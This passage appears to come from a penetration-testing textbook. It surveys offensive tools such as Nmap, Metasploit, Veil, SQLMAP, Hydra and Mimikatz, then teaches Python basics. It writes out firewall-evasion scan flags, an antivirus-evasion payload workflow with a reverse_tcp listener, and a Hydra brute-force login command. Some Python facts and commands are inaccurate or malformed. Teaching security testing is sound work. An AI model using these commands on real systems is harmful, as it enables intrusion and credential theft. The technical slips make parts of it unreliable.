The next layer is the application framework which manages the functions of the smartphone voice call management and location-based services such as GPS.

The Android run-time consists of Java libraries and Dalvik VM which enhance memory management.

The libraries include the kernel libraries and SQLite which is a database for storing data.

Finally, we have the Linux kernel, which is the core of the Android OS.

# [Client-Side Testing](#toc.xhtml_s32a)

If the penetration testers want to access any functionality of the mobile application and the application data storage locations, he/she needs to root the smartphone, which means that the pen tester has root access to the device system code.

This allows them to install any software that cannot normally be installed. Jailbreak on IOS means you have root access to the mobile phone and access all OS functionalities (and it's like Sudo or SU on Linux operating systems). When it comes to mobile application assessments, the pen testers should test both the client-side and server-side.

The client-side tries to find vulnerabilities in the application itself (APK or i**Phone Application Archive** (**IPA**)) that can be exploited by user interaction; either remotely or physically. For example, the application might be storing sensitive data such as credentials without using any encryption; or the application might be vulnerable to SQL injection or cross-site scripting; or it might accept any external certificate.

# [Server-Side Testing](#toc.xhtml_s33a)

In server-side testing, the penetration testers should test the communication between the application and the server-side. As we know, the application should interact with the online server that takes data and news updates and authenticates users from it. They should find potential vulnerabilities in the communication, like insecure transfer of credentials over unencrypted communication. They should also test the web server itself and deal with normal web application penetration testing.

# [Common Mobile Application VAPT Tools](#toc.xhtml_s34a)

The most used methodology by mobile application penetration testers is The **Open Web Application Security Project** (**OWASP**) top 10 which covers both clients and server-side testing in the application. Many tools are used to find security vulnerabilities in mobile applications, but we will have a quick look at the most common tools used by pen testers in this section.

As we can see, the following image displays the top 10 Mobile Application vulnerabilities:

![](images/Figure-1.7.jpg)

**Figure 1.7:** OWASP Mobile Top 1

The first thing the pen testers need to start the mobile application assessment is an emulator which is a virtual machine for the Android system. This allows them to install applications with root access for IOS. The most famous Android emulator is (Android Studio) and (Android Virtual Drive).

There is no emulator for iOS as it's not an open-source system; so, you need to Jailbreak iPhone devices. Using root access or jailbreaking is very important for the static analysis of applications as the pen tester can analyze how the application is behaving and how it stores its data. For example, the pen tester can test if the application stores the data and its database in cleartext or not.

There is also a tool called **Android Debug Bridge** (**ADB**) that works on Android and enables the tester to analyze every file on the application. Reverse engineering the application is also essential as it can tell the pen tester if the application is badly coded or not. It also indicates whether the application is likely to leak sensitive information such as internal server IPs or credentials. The best tool to do this is the Java Decompiler for APK applications.

Many other tools are available for testing mobile applications. The best virtual machine that gathers all the tools for testing Android is MobiSec. From my experience, most of the vulnerabilities that exist on Android also exist on the iOS version.

# [Penetration Testing Tools](#toc.xhtml_s35a)

The tools that will be discussed in this section are the most famous tools that are used during penetration testing assessments. Some of these tools will be discussed in more detail in the coming chapters, including how to use them with Python and how to create scripts that have similar functionality to these tools. The tools that will be discussed in this section are organized based on the penetration testing phases that we discussed previously.

# [Recon and Service Identification Tools](#toc.xhtml_s36a)

Recon and service identification tools are used to identify the target open services and applications. These tools are used in the first phase of the penetration testing process to allow the pen tester to understand the target environment and identify the potential service that has vulnerabilities so that he/she can start focusing on them.

# [Network Mapper (NMAP)](#toc.xhtml_s37a)

NMAP (**[https://nmap.org/](https://nmap.org/)**) is one of the most powerful tools that are used by administrators and security professionals. It allows you to identify the statuses of ports and services on networks and applications. It also has scripts, the **NMAP Scripting Engine** (**NSE**), that can exploit different services. It's a good practice to scan your network or your application to find out which services are used and which services aren't. NMAP may not be the fastest scanner tool, but it is the most accurate. It scans both TCP and UDP protocols. NMAP will be discussed in more detail in *[Chapter 5, Python Network Modules and NMAP](#c05.xhtml)*.

*   **Execution Example:** nmap -PN -sS -sV –oA scan the results (IP or Domain Name).
    *   **`-PN`: Normally, NMAP determines the active hosts by using ping scan; so we use –Pn to disable ping scan and treat all scanned hosts as active hosts.**
    *   **`-sS`: Refers to the scan method. In this case, we are using the SYN scan. We will discuss other scan types in *[Chapter 5, Python Network Modules and Nmap](#c05.xhtml)*.**
    *   **`-sV`: Identifies the scanned services.**
    *   **`-oA`: Indicates that the scan results should be saved.**

# [Bypassing Firewalls with NMAP](#toc.xhtml_s38a)

Firewalls and intrusion prevention systems make it difficult for penetration testers to scan open ports, identify live services, and block scan packets. Therefore, NMAP comes with many methods to bypass firewalls. One of these methods is to fragment the packets, which is indicated by **`–f`**, which splits the TCP header packet into several packets to make it harder for firewalls to identify them. Another method is to randomize the target host order, indicated by--randomize-hosts - Randomize target host order, which is used when the penetration tester is scanning an entire range of hosts in random order. You can also use mixed methods, such as: nmap **`-PN -sS -sV -f --randomize-hosts 192.168.1.1/24`**. Many other methods can bypass firewalls; to find out more, check out the NMAP user manual.

# [theHarvester](#toc.xhtml_s39a)

**theHarvester** is one of the most used **Open Source Intelligence** (**OSINT**) tools written in Python. It identifies and gathers all companies’ public emails from locations such as Google, LinkedIn, and PGP. This tool is very common for red teaming assessments when it comes to social engineering and phishing.

# [Maltego](#toc.xhtml_s40a)

Maltego is data mining software that collects all possible information for a domain and presents it in graphs for analysis. The types of data that are collected are emails, domains and sub-domains, IPs, people, DNS names, documents, and files. It's very useful for penetration testers to collect information about a specific target and to understand how the domain and sub-domains are connected, along with DNS names. It is also smart, as it is an (OSNIT) tool, and so it can be used for social engineer engagements.

# [Netcat](#toc.xhtml_s41a)

**Netcat** (**NC**) is one of the first port and service identification tools. It has many features that allow the penetration tester to identify both open and closed ports. It is also used to transfer files from host to host. When we send a payload to a target host, NC can also act as a listener waiting to establish the connection that is coming from our payload.

# [Exploitation Tools](#toc.xhtml_s42a)

Exploitation tools are used to exploit the identified vulnerabilities on the system, network or applications. They give the pen tester the ability to prove the existence of the vulnerabilities, which is **proof of concept** (**POC**).

# [Metasploit](#toc.xhtml_s43a)

Metasploit is the most famous complete exploitation framework written in Ruby. It was created by HD Moore in 2003 and is used by penetration testers and security professionals to test networks, systems, applications, the web, and **Voice Over Internet Protocol** (**VOIP**) vulnerabilities. The open-source framework project not only exploits unpatched vulnerabilities but also has anti-forensics and evasion tools. Besides, it can interact with other tools such as NMAP.

The Metasploit framework consists of many components. The main interface is the MSFconsole; also known as the MSF CLI interface. This provides an all-in-one centralized console (a CLI) which allows for efficient access to all options that are available in the Metasploit framework. There are many components of Metasploit, as can be seen in the following figure:

![](images/Figure-1.8.jpg)

**Figure 1.8:** Metasploit Architecture

**Source: [https://hydrasky.com/network-security/metasploit-tutorial-part1/](https://hydrasky.com/network-security/metasploit-tutorial-part1/)**

The MSF modules are the following:

*   **Auxiliary Modules**: These are the modules that carry out activities such as scanning, fuzzing, or sniffing. They don’t give you a shell. They are helpful in penetration testing to test vulnerabilities without exploitation.
*   **Exploit Modules**: These are the modules that carry out exploitation of existing vulnerabilities and give the penetration testers access to the targeted system. There are two types of the exploit modules:
    *   **T** **Server-Side Exploit Modules**: This, on one hand, exploit a specific target, such as a service, run until completion, and then exit automatically.
    *   **T** **Client-Side Exploit Modules**: This, on the other hand, wait for incoming connections from the hosts as they connect. They almost always focus on the client-side, such as web browsers, or FTP clients.
*   **Post Modules**: This is a part of exploits. These are modules that carry out escalation privilege and gather system information. They are useful after you gain system access.
*   **Payload Modules**: These simply consist of code that runs remotely. There are two types of payloads:
*   **Inline (non-staged) Payloads**: These are single payloads that contain the full shellcode. The disadvantage of this type of payload is its size since it contains the full shell. An Example of non-staged payload code example is (windows/meterpreter_reverse_tcp).
*   **Stager Payloads**: These are payloads that set up a connection between the attacker and the target. The payload is divided into two parts: the stager and the stage. First, the attacker sends the exploit with the stager to the victim's machine. Then, the stager downloads the stage and injects it into the memory. An example of a stager payload is: (windows/meterpreter/reverse_tcp).
    *   One technique that is commonly used by stager payload is Reflective **Dynamic-link library** (**DLL**) Injection, which is injected into the running process in the victim's machine.
    *   An example is **Virtual Network Computing** (**VNC**).
*   **NOP Modules**: These contain dummy data to keep the payload sizes consistent.
*   **Encoder Modules**: Encoder modules in metasploit are used to encode or encrypt the payloads we create, to be able to bypass IDS and Anti-virus software’s in the target machine. We can create payloads and using encoders by using **`msfvenom`**, which is a combination between **`msfpayload`** and **`msfconsole`**, it creates different system shells and can encode the payload to bypass different security detection systems.

# [Veil](#toc.xhtml_s44a)

Veil is a Python framework that works with Metasploit. It creates payloads and shells that bypass anti-virus solutions by changing the signature of the created payloads. It has many encoding methods such as the well-known **Advanced Encryption Standard** (**AES**). It also can make random changes to the payload. It is similar to the polymorphic malware that changes as it moves from host to host. Veil is capable of converting payloads into executables using Pyinstaller or Py2Exe.

The following screenshot is an example of the Veil-Evasion tool interface:

![](images/Figure-1.9.jpg)

**Figure 1.9:** Veil-Evasion Tool Interface

We can install Veil-Evasion on Kali using the following commands:

**`apt-get -y install git`**

**`git clone https://github.com/Veil-Framework/Veil-Evasion.git`**

**`cd Veil-Evasion/`**

**`cd setup`**

**`setup.sh –c`**

When you select your generated payload, Veil will ask for your IP addresses (the attacker IP), and the port that is listening for the incoming connection:

**`> set LHOST 192.168.1.150`**

**`> set LPORT 33137`**

The next step is to open Metasploit:

**`sudo ./msfconsole`**

**`use exploit/multi/handler`**

**`set payload windows/meterpreter/reverse_tcp`**

**`set lport 33137`**

**`set 192.168.1.150`**

**`exploit –j`**

Once the listener is ready, you can drop the generated payload in your virtual operating system and return it to your listener. You should then have access to the targeted system. However, veil and many other antivirus evasion tools are only effective for a certain amount of time. Real evasion happens when you can create your payload from scratch.

# [Burp Suite](#toc.xhtml_s45a)

Burp suite is one of the best platforms and proxy intercepts that perform web application assessments. It has many functionalities that make life easier for penetration testers and application developers to find security holes within an application. It is the best platform to use if you are looking for business logic vulnerabilities that cannot be detected by normal scanners. Burp suite comes with many features, including the following:

*   **Spider**: This crawls web applications and determines how applications work.
*   **Scanner**: This scans applications for known vulnerabilities.
*   **Intruder**: This function can perform automated attacks on web applications by generating malicious HTTP requests.
*   **Repeater**: This is a simple function that can be used to perform manual tests for an application.

You can manipulate or create custom web requests and see how the application responds to your request. We will find out more about the burp suite in *[Chapter 9, Attack Web Applications with Python](#c09.xhtml)*.

# [SQLMAP](#toc.xhtml_s46a)

SQLMAP is open-source software that exploits different database vulnerabilities like SQL-Injection. It allows you to inject code into these vulnerabilities. You also have the option to take over a database server by providing a shell to the attacker. SQLMAP comes with many features; such as a tamper which allows the attacker to encode their payload to bypass web application firewalls (WAFs), and dump databases, users, passwords, and files. You can also use SQLMAP to escalate privileges inside the database server. SQLMAP comes with the option to interact with metasploit and give the attacker a meterpreter shell.

# [Social-Engineering Toolkit](#toc.xhtml_s47a)

Social engineering toolkit is an open-source framework written in Python, which provides many functions to exploit and attack human elements. It's the most used tool in social engineering assessment. It has many options; such as a spear-phishing attack which allows the attacker to create a phishing template. It also has a web cloning attack option; that means the attacker can clone any website and test human awareness. Another option is an SMS spoofing attack which allows you to send any SMS to any number. This is used extensively when it comes to physical assessments. The social engineering toolkit has many other options and methods to attack internet wireless and QRCode. It can also interact with metasploit.

# [Cracking Tools](#toc.xhtml_s48a)

Cracking tools are tools that are used to crack the passwords used for authentication. Cracking tools are also used by penetration testers to ensure password complexity.

# [Hydra](#toc.xhtml_s49a)

Hydra is a very famous tool that can conduct brute force attacks based on dictionaries. It supports over 40 services, including SSH, FTP, Telnet., VNC, and MYSQL. It has many features that are very useful for security researchers. It supports IPv6, and many platforms such as MAC, UNIX, and Windows. Kali Linux has a password **`list /usr/share/wordlists/rockyou.txt.gz`**, which can be used to crack service passwords.

An example of Hydra command:

**`hydra -t 2 -V -f -l admin -P rockyou.txt 192.168.25.138 ftp:`**

*   **`-t`** indicates that Hydra should submit two login attempts at the same time.
*   **`-V`** shows the verbosity of Hydra tasks.
*   **`-f`** makes hydra quit if it finds a matching password.

Hydra is also capable of multi-tasking; you can use password lists to attack the username and the password at the same time.

# [John the Ripper](#toc.xhtml_s50a)

John the Ripper is an open software tool. Its function is to crack passwords and identify the hash type. It's available for Windows, Linux, and MAC. John the Ripper can crack different software and system password hashes including MD5, Blowfish, Kerberos AFS, LM hash and MYSQL. It also has the option to be used in dictionary attacks that are based on word lists of strings that are encoded and compared with the output hash of the list. John the Ripper can also perform brute force attacks, which is trying many clear text passwords, but this mode can take a very long time unless the targeted password is simple.

The following is an example of running John against a hash file from within the John folder if the **`hashfile`** is located there:

**`./john hashfile`**

To run John with a word list, use the following command:

**`./john --wordlist=password_list hashfile`**

John the Ripper is very powerful when the penetration tester has access to certain systems or databases and collects some hashes that need to be cracked to escalate their privileges.

# [Mimikatz and Incognito](#toc.xhtml_s51a)

Mimikatz is an open-source tool that allows penetration testers to dump saved plain text passwords and hash windows inside **Windows Local Security Authority Subsystem Service** (**LSASS**), like `NTLM_Hashes` which is very useful for pen-testers when they gain access and want to escalate their privileges. It is built-in inside metasploit.

Incognito works in the same way, but instead of stealing passwords and hashes, it steals windows tokens to escalate privileges. Tokens are keys that are stored in windows that prevent you from having to log in every time you access a service or a file. Incognito is also built-in with metasploit.

# [The Basics of Python3](#toc.xhtml_s52a)

Before we start learning how to create Python scripts, there are a few concepts that we need to know about Python. Python allows penetration testers and programmers to save time by creating scripts that accelerate a job or task performance. This is necessary these days because we are facing highly dynamic environments and we often have solutions that need to be assessed constantly to ensure their effectiveness. Also, Python is useful if you want to edit your scripts and functions when facing changes in your environment rather than create new ones.

Bear in mind that to create a clean code, it is best to avoid having too many spaces in your lines. You should also comment on every section in your code so you can remember what your code does. This will make life easier for you if you want to add more functions.

# [The Difference Between High Level and Scripting Languages](#toc.xhtml_s53a)

The difference between scripting languages (such as Python, Ruby, or Perl) and high-level languages (aka compiled languages such as C, C++, or Java) is that compiled languages need a compiler to be able to run on the machine. They also run faster, because they are converted to machine languages rather than scripting languages. Compilers analyze any errors in your code at once, unlike scripting languages which analyze code errors line by line. You can edit your code in scripting languages faster than in compiled languages as you don't need a compiler to run or test your edits. Scripting languages like python are very useful because they contain many native libraries that help you to run tasks. Scripting code is portable and you can run it in many locations, as long as an interpreter is available. Also, scripting languages are easier to read and understand. Compiled languages are likely to require more lines than scripting languages to carry out the same function. The following table will show the brief the difference between high level and scripting languages:

| **Difference between high level and scripting languages** |
| **High level language** | **Scripting language** |
| Need a compiler | No compiler needed |
| Editing code is slower | Editing code is faster |
| Less native libraries | Many native libraries |
| Run faster | Run slower |
| Harder to read and understand | Easier to read and understand |
| Many lines to run a task | Few lines to run a task |

**Table 1.1**

# [Powerful Python](#toc.xhtml_s54a)

As a penetration tester, you may face highly secure environments that prevent exploitation frameworks and hacking tools from being run. This is where Python comes in: it allows you to create scripts that can carry out the same functions as hacking tools. Nowadays, you will find that Python is already installed on many Linux, Windows, and MAC systems and that many web servers run Python as well. The Python interface allows the pen tester not only to test new code to execute new functions but also to import modules or other scripts as modules and use them to create very powerful tools.

There is always the question of what programming language to use in any context. The answer is: actually, any programming language you like. Many powerful tools have been written in compiled languages, such as Burp Suite or Cain and Abel. Choosing a language involves considering what the program will be used for. We are using Python here because it is very useful for IT security professionals during engagements when the purpose is to identify or attack networks or applications in a very short time and generate proof of concepts of the vulnerabilities.

# [The Difference between Python 2.X and Python 3.X](#toc.xhtml_s55a)

Before starting any new project, you may be wondering whether to choose Python 2.x or Python 3.x. You can use either of them since they support the same libraries. Python 2.0 was founded in 2000 and the latest version, 2.7, was founded in 2014\. Now, most Python code you will see online is written using version 2.7\. On the other hand, Python 3 was released in 2008, and the latest version, 3.7, was released in 2018. Many developers nowadays are creating libraries that are compatible with Python 3.X, as python 2.X libraries are not compatible with Python 3.X. While you can use Python 2.x libraries in Python 3.x, this is quite a hard task for professional Python programmers.

Python 3.X has improved its integer calculations. In Python 2.X, if you want to divide 7 by 2, the result would be 3\. If you want the exact result, you would have to write 7.0/2.0 = 3.5\. In Python 3.X, you can simply write 7/2, and the result will be 3.5.

There are also small syntax changes. When using the print function, for example, in Python 2.X, you can print "Hello World!". In Python 3.X, however, you should put this between parentheses, as follows: ("Hello World").

Another difference is that Python 3.X stores strings as Unicode by default, unlike Python 2.x which requires the programmer to add "u" to the string to convert it to Unicode. This change is very useful for programmers since Unicode is more versatile than ASCII strings.

To conclude, if you want to start learning Python, I would recommend that you start with Python 3.X, as many companies now are upgrading their environments to use Python 3.X.

*[Table 1.2](#c01.xhtml_tab1_2)* will show the difference between Python 2.x and Python 3.x:

| **Difference Between Python 2.x and Python 3.x** |
| **Python 2.X** | **Python 3.X** |
| Not support Python 3.x libraries | Support Python 2 libraries |
| Integer calculations require using (.0) | Improved integer calculations |
| Old Syntax | Syntax changes |
| Need a (U) to convert to Unicode | Stores strings as Unicode |

**Table 1.2**

# [Setting up Your Environment](#toc.xhtml_s56a)

You can download Python 3.X from **[https://www.python.org/downloads/](https://www.python.org/downloads/)** and install it on any operating system of your choice. In this book, we will use Linux. Python 2.X is already installed on most Linux operating systems; so, you just need to install the 3.X version. The interpreter will be installed by default along with the built-in libraries for other third-party packages. You can find third party packages on **[http://pypi.python.org/pypi/](http://pypi.python.org/pypi/)**.

**Note: Be aware of environmental variables; paths locations are very important for executing scripts. For example, the environmental variable being declared in Windows is as follows:**

**C:\Users\psycho\AppData\Local\Programs\Python\Python37-32**

The following code snippet shows the environmental variable that is declared in Linux as we add the first line of our script. This line is ignored by Windows and Linux as it's a comment:

**`#!/usr/bin/python3`**

When you run your script, you don't need to mention the path; you just open the Terminal in Linux and run Python3 script.py, or open the cmd in windows and run the (**`script.py`**) script directly. If there are any future errors involving the operating system not identifying the correct path, then you have to mention the environmental path.

In this chapter, we are going to learn the basics of python by executing different scripts on every python function or module so that you get used to using python in penetration testing. We are going to follow a basic method that executes the script without any selected target software to give us the expected results.

You may come across different python editors, such as Eclipse + PyDev, Sublime Text, or Vi / Vim. You can choose any that you are comfortable with, or you can use the default IDLE. In windows, you can find it here:

**`C:\Users\psycho\AppData\Local\Programs\Python\Python37-32/python.exe.`**

In Linux, you can find it in **`/usr/bin/python3`**. In this book, we are going to use Sublime Text as it supports all operating systems.

# [Setting up Third-Party Libraries](#toc.xhtml_s57a)

In this chapter, we will install third-party libraries, including the NMAP module. To do this, download the library from [https://pypi.org/project/python-nmap/](https://pypi.org/project/python-nmap/). If you are using Windows, just extract the zipped file and type “setup.py install” from the CMD and the library will be installed. For Linux, there are many ways in which you can do this. The easiest way to do this is to use the python module provided through setup tools, by typing **`sudo easy install python-nmap`**. Alternatively, you can use pip by typing in the following command: **`sudo pip install python-nmap`**. Another option would be to download the library package and un-tar it as follows: **`tar -xzvf python-nmap-0.6.1.tar.gz`**. You can then use **`sudo python setup.py install`** to install the library.

# [Your First Python Script](#toc.xhtml_s58a)

Like any other scripting language, our first script will aim at printing out a **`"Hello World!"`** message. We will save it using the **`.py`** extension. You can either use an interpreter or a text editor. We are going to put our first line as a comment by adding a **`#`** symbol: **`#!/usr/bin/Python3`**. Comments are very important as they make your code more understandable. We will enter our first line, which will be **`>>> print ("Hello World!")`** and save the script as (**`.py`**). We will then run the file. The complete script is as follows:

`>>> #!/usr/bin/Python3`

`>>> print ("Hello World!")`

`Hello World!`

If we want to print out a statement line below **`Hello World`**, we will use (\n) at the end of your first statement. This tells your script that there will be a new statement under the first one:

`> #!/usr/bin/Python3`

`>>> print ("Hello World!\n")`

`>>> print ("My first Script")`

`Hello World!`

`My First Script`

After executing our first script by calling (python3 (script name), it will print out a Hello world statement in our terminal.

# [Modules and Imports](#toc.xhtml_s59a)

As we mentioned before, modules are very important when you start a project with Python, as they allow you to import many functions out of built-in modules that are supported by Python. We will now start to import our third-party module to our previous "Hello World!" script. In this case, we want to present our statement on the screen in color, so we are going to use the third-party module colorama 0.4.1\. We first need to download and install this module. After that, we call the module using **`import colorama`**.

This allows us to import all module functions by referencing them similar to a function. You can reference the module and the function within the module as **`module.function()`**. You can also import specific functions in the module (using **`colorama import Fore`**), which is better in some cases if you only want to use a specific function in the module to avoid using more space in memory. Our code will look as follows:

`#!/usr/bin/Python3`

`import colorama`

`from colorama import Fore, Back, Style`

`print (Fore.CYAN + "Hello World!\n")`

`print (Fore.GREEN + "My first Script"`

![](images/Figure-1.10.jpg)

**Figure 1.10:** Hello World Execution

As we can see in the first line, we imported the function. In the second line, we imported the specific color functions. Then, we added **`Fore.CYAN`** and + so the first statement was printed in cyan. We did the same in the second statement to print it in green. If we didn't add **`Fore.GREEN`** in the second statement, the whole code would have been printed in cyan as no other colors were mentioned.

# [The Most Common Hacking Libraries](#toc.xhtml_s60a)

We mentioned the colorama library as an example to learn how to import a module. There are many hacking libraries that penetration testers use to help understand the security of a network or web application. In this section, we are going to go through the main libraries that are frequently used by penetration testers:

*   **`Impacket`:** This is a third-party library that is used to craft and decode network packets. It includes support for higher-level network protocols such as NMB and SMB.
*   **`Python Nmap (libnmap)`:** This is also a third-party library that automates or schedules nmap scans regularly and compares nmap scans to generate graphs.
*   **`Socket`:** This is a built-in library supported by python. It's simply a low-level networking interface that is used in case of the need to perform any type of low-level connection (such as TCP or UDP). It can also be used to discover the statuses of ports and services in your networks and applications.
*   **`Scapy`:** This third-party library is very useful for penetration testers and network administrators as it is used to send, sniff, dissect, and forge network packets. It can be used interactively.
*   **`Requests/BeautifulSoup`:** This third-party library was developed to help IT security professionals understand the security in web applications. It’s an elegant and simple HTTP library, built for human beings.
*   **`urllib3`:** The `urllib3` module defines functions and classes that help in opening URLs. Those functions in `urllib3` enable you to deal with digest authentication, redirection, cookies and have Proxy support for HTTP and SOCKS. It is a built-in library that is used for Python 2.X.

These libraries will be used in the next chapters. Before we start using them, we are going to look in detail at the basics of Python to create our script project.

# [Python Variables](#toc.xhtml_s61a)

Variables are simply reserved memory locations to store values. This means that when you create a variable, you reserve some space in the memory to store that value. There are many types of variables, such as integers, real numbers, Booleans, strings, and tuples. Before we explore different python variables, we need to start with Python indentation.

# [Indentation in Python](#toc.xhtml_s62a)

When we start any python project, we need to think about the indentation to prevent any code errors. Indentation is the leading white space (including both spaces and tabs) at the beginning of a logical line. It is used in **`if`** statements, which will be discussed later in this chapter. When it comes to writing simple print statements, as we did previously, we don't use indentation.

# [Numbers and Math in Python 3](#toc.xhtml_s63a)

Python numbers store numeric values such as integers, floating points and complex numbers. They are defined as **`int`**, **`float`**, and **`complex`**. Python 3 no longer supports long integers which are integers that have unlimited length; while in Python2.x, they are represented by **`long()`**. In Python3, integers have an unlimited size and we no longer use **`long();`** we just use **`int()`**. When you write your code, you can convert integers to floats and vice versa as Python has built-in methods that allow you to make this conversion easily.

Example code differentiating between integer, float and complex numbers:

`int = 20`

`float = 1.2`

`complex numbers = 66.j`

You don't need to remember the number types as Python provides you with the ability to find out the number type by typing a number.

An example code showing simple math calculations using Python:

`>>> 5 * 5 = 25`

`>>> 5/2 = 2.5`

`>>> 5/5 = 1.0`

As we can see in Python, in the case of division it prints a float number. Any two integers will return a float number. In many cases, we convert value types to manipulate the value or do some calculations. If we need to convert an integer to a float, we type float (integer), such as **`>>>float(44)`**. The result will be returned to 44.0\. Alternatively, we can use float as (f) if we want to print the code, as follows:

`>>>f = 44`

`>>>print (float (f))`

`44.0`

`>>>`

We can also convert floats to integers by using **`int()`**, which works similarly as float(). We can simply add a float inside **`int()`**, as follows:

`>>>int(55.9)`

`55`

We can also use the print function to print out the conversion, as follows:

`>>>a = 55.3`

`>>>b = 34.5`

`>>>print(int(a))`

`>>>print(int(b))`

This section has shown how easy it is to convert integers to floats and vice versa.

# [Strings in Python 3](#toc.xhtml_s64a)

Strings are a sequence of characters, sentences, or words. We store them in single quotes or double quotes; so 'Hello' is equal to "Hello". Both of these are strings and string functions that are represented as **`str()`**. You can either print the strings directly, or you can assign the string to a value and print that value, which will give you the same result:

![](images/Figure-1.11.jpg)

**Figure 1.11:** (Print Hello using str()))

There are three functions for strings. We can convert strings to either lower or upper case, and replace old strings with new strings. These functions are **`str.upper()`**, **`str.lower()`**, and **`replace (old, new)`**, for example:

![](images/Figure-1.12.jpg)

**Figure 1.12:** Strings Functions

When we are dealing with strings in our code, we sometimes have to write some words that have apostrophes, such as **`it's`**. Python cannot understand the difference between apostrophes and single quotes; so we need something called **an escape character** to tell Python that it is just an apostrophe and not a single quote. Of course, we can write the same word in double-quotes, and we won't get an example:

![](images/Figure-1.13.jpg)

**Figure 1.13:** Using Escape character

As we can see in *[Figure 1.13](#c01.xhtml_fig1_13)* when we print word (**`It’s`**) without using the escape character (**`\`**) it prints an invalid syntax error.

# [String Formatting Operator](#toc.xhtml_s65a)

In Python, we have what is called a string formatting operator, **`%`**, which is made for long strings and numbers. **`%s`** is assigned to strings and **`%d`** is assigned to numbers:

**`>> print ("My favorite programming language is %s.` `For me it\'s number %d!"` `% ('python',`**

**`1))`**

My favorite programming language is Python. for me it's number 1!

As we can see here, **`%s`** is replaced with the word **`python`** and **`%d`** is replaced with the number 1.

We just gave basic escape characters in that section, and we are going to learn more about escape characters when we start to create hacking scripts in the coming chapters.

# [Slicing and Lengths in Python 3](#toc.xhtml_s66a)

Before we talk about slicing, we need to know how strings are indexed. Let's take the words "python pro" as an example:

**`P  y   t  h  o  n      p  r  o`**

**`0  1   2  3  4  5  6  7  8  9`**

In programming, letter counting or indexing starts from (0). As we can see in the preceding example, the letter **`p`** is numbered as 0 and the letter **`n`** is numbered as 5. Space also counts.

You can find out the length of any string by typing the following:

**`>>> example = "python pro"`**

**`>>> print(len(example))`**

**`10`**

When we want to print out or replace a character in a string, we need to mention the word index number, as follows:

**`>>> example = "python pro"`**

**`>>> example [0]`**

**`'p'`**

If we want to print out a range of characters starting from the second character and ending with the sixth character, we can do as follows:

**`>>> print ("example[2:6]: ", example[2:6])`**

**`example[2:6]: thon`**

If we want to update the string, we can do the following:

**`>>>example = "python pro"`**

**`>print (example[:7] + 'Programming')`**

**`python Programming`**

Here, we have used slicing. We escape the first seven characters, including space, and start changing the word pro to Programming. If we want to change the first word, we can use the same method but the other way round: [7:]. You can play with slicing by adding code like -2, which indicates that the first two characters should be cut.

# [Python 3 Conversions](#toc.xhtml_s67a)

We have learned so far how to convert from an integer to a float and vice versa. We are now going to learn how to convert strings to integers and vice versa. As we know, strings are represented as **`str()`**. If we have a number, let's say 30, and we want to convert it into a string, we can do this using **`str(30)`**. Alternatively, we can put the number 30 between single quotes or double quotes, and this will print it out as a string:

**`>>> example = "python"`**

**`>>> number = 30`**

**`>>> print ("i love " + example + str(number) + " Times")`**

**`i love python 30 Times`**

We can do the same to float numbers. If we put 55.223 inside `str()`, it will be converted to a string.

We can also convert strings to numbers, which is done using `int()`:

**`>>> python = 5`**

**`>>> python3 = int(python)`**

**`>>> print (python3)`**

**`5`**

Converting is very useful in any python project for printing results both during and after script execution.

# [Lists in Python 3](#toc.xhtml_s68a)

Lists are data structures that hold values separated by commas inside square brackets ([]). These values can either be strings or integers. It's easy to manipulate the data inside lists, as shown in the following example:

**`>>> example = ['python', 'is', 'number', 1]`**

**`>>> print (example)`**

**`['python', 'is', 'number', 1]`**

We can convert strings to lists using the **`str.split('')`** function:

**`>>> example = ['python', 'is', 'number', 1]`**

**`>>> print (example [-1])`**

**`1`**

**`>>> print (example [1])`**

**`Is`**

Python gives you the ability to append values at the end of lists using **`lst.append(42)`**. You can also remove a value from a list by using **`example.pop(0)`**:

**`>>> example.append("Hi")`**

**`>>> print (example)`**

**`['python', 'is', 'number', 1, 'Hi']`**

**`>>> example.pop(0)`**

**`'python'`**

**`>>> print (example)`**

**`['is', 'number', 1, 'Hi']`**

As you can see, we have added the word **`hi`** at the end of our list. When you want to remove a value, you just mention the value number, remembering to start counting from 0.

# [Tuples in Python 3](#toc.xhtml_s69a)

Tuples are sequences of python objects that are immutable. They're just like lists, but the difference is that you can't edit tuples. Tuples also use parentheses, not square brackets:

**`>>> tuple = ('Python', 'World', 10, 20)`**

**`>>> tuple1 = ('Pro', 'Hit', 30, 40)`**

**`>>> print (tuple)`**

**`('Python', 'World', 10, 20)`**

We can access the values in a tuple in the same way as in a list: using slicing and mentioning the index number. We can also update the tuple using the addition sign (+) or delete it using (`del`):

**`print ("tuple[0]: ", tuple1[2])`**

**`tuple[0]: 30`**

**`>>> tuple2 = tuple + tuple1`**

**`>>> print (tuple2)`**

**`('Python', 'World', 10, 20, 'Pro', 'Hit', 30, 40)`**

**`>>> del tuple`**

**`>>> print (tuple)`**

**`<class 'tuple'>`**

The preceding code shows how we can update tuple by using sign (+) and also delete tuple using (**`del`**).

# [Dictionaries in Python 3](#toc.xhtml_s70a)

Dictionaries are values that we can access via keys and not via their position. Each key is separated from the value by a colon (:). For example {'Key' : 'Value'}. Dictionaries use curly braces and, like lists, their values are separated by commas. Dictionary values are very flexible; you can add objects, strings, or integers. The keys, however, are immutable, which means you can't change them:

`>>> dictionary = {'language': 'Python', 'Version': 3, 'Purpose': 'Hacking'}`

`>>> print (": ", dictionary['Version'])`

`: 3`

In a dictionary, you can change the key values or add new key or delete them. For example:

**`> dictionary['Version'] = 4`**

**`>>> print (": ", dictionary['Version'])`**

**`: 4`**

**`>>> dictionary['target'] = "Ethical"`**

**`>>> print (": ", dictionary['target'])`**

**`: Ethical`**

We now know how to deal with different Python variables and how to shift among them. We are also aware of tuples, lists, and dictionaries. In the next section, we will learn about Python statements.

# [Statements in Python 3](#toc.xhtml_s71a)

Statements in scripting languages are based on true or false conditions. In Python, we have many statements, including **`if`**, **`else`**, **`elif`**, **`for`** loops, while loops, and conditional handlers. They are useful in penetration testing. For example, if you write a script that is looking for a specific vulnerability, you can tell the program that if it finds a vulnerability, it should print the output; otherwise, it should proceed. Similarly, many scripts that carry out DDOS attacks are based on while loop conditions.

# [If/else statements](#toc.xhtml_s72a)

If/else statements are combined. The idea is that if a specific condition is met, the output should be executed; else another output should be executed. For example:

![](images/Figure-1.14.jpg)

**Figure 1.14:** Code showing (if/else) statement

The output for the preceding code is as follows:

![](images/Figure-1.15.jpg)

**Figure 1.15:** Show the execution of (if/else) statement

